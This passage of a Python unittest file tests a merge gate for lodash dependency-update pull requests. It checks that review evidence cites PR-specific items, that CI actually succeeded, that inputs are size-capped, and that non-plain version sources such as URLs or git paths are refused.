        self.stays_on_owner_route(f, "committed through GitHub")

    def test_m2_the_two_known_bypass_strings_are_refused(self):
        for text in ("no issues found anywhere in this change so everything is fine", "everything checked out fine here and nothing looks wrong at all today"):
            with self.subTest(text):
                body = raw_record(security=text)
                self.stays_on_owner_route(World(comments=[{"author": {"login": ME}, "body": body}]), "security evidence cites nothing")

    def test_m2_every_dimension_must_cite_something_from_this_pr(self):
        generic = "Reviewed the whole change carefully and found the result safe, specific and consistent with the earlier version"
        for dim in omg.MAINT_DIMENSIONS:
            with self.subTest(dim):
                body = raw_record(**{dim: generic})
                self.stays_on_owner_route(World(comments=[{"author": {"login": ME}, "body": body}]), f"{dim} evidence cites nothing")

    def test_m2_accepted_citations(self):
        for cite in ("lodash", "4.17.21", "package-lock.json", "aaaaaaa", "bbbbbbbbbb", "package.json"):
            with self.subTest(cite):
                text = f"Reviewed the update and found it safe and consistent with the earlier one; cited item: {cite} here."
                body = raw_record(security=text)
                self.eligible(World(comments=[{"author": {"login": ME}, "body": body}]))

    def test_m2_lookalike_and_foreign_citations_do_not_count(self):
        for cite in ("lodashx", "evil-lodash", "xlodash", "@lodash", "lodash-es", "4.17.211", "4.17.21.1", "deadbeef", "other.json", "ccccccc"):
            with self.subTest(cite):
                text = f"Reviewed the update and found it safe and consistent with the earlier one; cited item: {cite} here."
                body = raw_record(security=text)
                self.stays_on_owner_route(World(comments=[{"author": {"login": ME}, "body": body}]), "security evidence cites nothing")

    def test_m2_a_basename_cites_a_file_in_a_subdirectory(self):
        w = World(contents={"web/package-lock.json": (b"1\n", b"2\n")}, comments=[{"author": {"login": ME}, "body": raw_record(
            compatibility="Reviewed the update and found it safe and consistent with the earlier one; cited: package-lock.json only.",
            security="Reviewed the update and found it safe and consistent with the earlier one; cited: web/package-lock.json only.",
            regressions="Reviewed the update and found it safe and consistent with the earlier one; cited: lodash only here.")}])
        self.eligible(w)

    def test_l1_hosted_ci_needs_a_real_success(self):
        for name, rollup in {"only skipped": [{"name": "ci", "status": "COMPLETED", "conclusion": "SKIPPED"}],
                             "only neutral": [{"name": "ci", "status": "COMPLETED", "conclusion": "NEUTRAL"}]}.items():
            with self.subTest(name):
                v, _, facts = self.check(World(statusCheckRollup=rollup))
                self.assertNotIn("approval_basis", facts)
                self.assertNotEqual(v, "PASS")
        v, _, facts = self.check(World(statusCheckRollup=[{"name": "ci", "status": "COMPLETED", "conclusion": "SUCCESS"},
                                                           {"name": "extra", "status": "COMPLETED", "conclusion": "SKIPPED"}]))
        self.assertEqual((v, facts["approval_basis"]), ("PASS", "maintenance-exception"))

    def test_l1_required_checks_come_from_githubs_merge_state(self):
        # The gate holds no branch-protection data; a missing or failing required check makes GitHub report BLOCKED, which already refuses.
        for mss in ("BLOCKED", "UNSTABLE"):
            v, _, facts = self.check(World(mergeStateStatus=mss))
            self.assertNotIn("approval_basis", facts, mss)
            self.assertNotEqual(v, "PASS")

    def test_l2_class_a_gains_only_the_advisory_fact(self):
        touched = pm.Fake()
        touched.pr["files"] = [{"path": ".github/workflows/ci.yml"}]
        plain = pm.Fake()
        plain.pr["files"] = [{"path": "src/a.py"}]
        v1, why1, f1 = self.check(plain)
        v2, why2, f2 = self.check(touched)
        self.assertEqual((v1, why1), (v2, why2))
        self.assertEqual(set(f2) - set(f1), {"non_exempt_paths_touched"})

    def test_l3_evidence_json_and_commit_message_are_size_capped(self):
        huge = raw_record(security="lodash " + "x" * 17000)
        self.stays_on_owner_route(World(comments=[{"author": {"login": ME}, "body": huge}]), "larger than")
        big = {COMMIT: {"verified": True, "type": "Bot", "login": "dependabot[bot]", "committer": "web-flow", "message": MESSAGE + "x" * 17000}}
        self.stays_on_owner_route(World(commit_info=big), "commit message is larger")

    def test_l3_version_ranges_must_be_plain_versions(self):
        for spec in ("latest", "*", "x", "next", "", "^latest", "1.x || 2", ">=1 <2", "beta", "http://x/y.tgz", "git+ssh://x/y", "file:../y", "github:a/b", "a/b"):
            with self.subTest(spec):
                after = pkg_after(dependencies={"lodash": spec})
                self.stays_on_owner_route(World(contents={"package.json": (PKG_BEFORE, after), "package-lock.json": (b"1\n", b"2\n")}), "package.json")
        before = pkg_after(); before["dependencies"]["lodash"] = "latest"
        self.stays_on_owner_route(World(contents={"package.json": (before, pkg_after(dependencies={"lodash": "^4.17.21"})), "package-lock.json": (b"1\n", b"2\n")}), "package.json")
        for spec in ("^4.17.21", "~4.17", "4", "4.x", "4.17.x", ">=4.17.21", "v4.17.21", "4.17.21-beta.1", "^4.17.21+build.5"):
            with self.subTest(spec):
                after = pkg_after(dependencies={"lodash": spec})
                self.eligible(World(contents={"package.json": (PKG_BEFORE, after), "package-lock.json": (b"1\n", b"2\n")}))


if __name__ == "__main__":
    unittest.main()
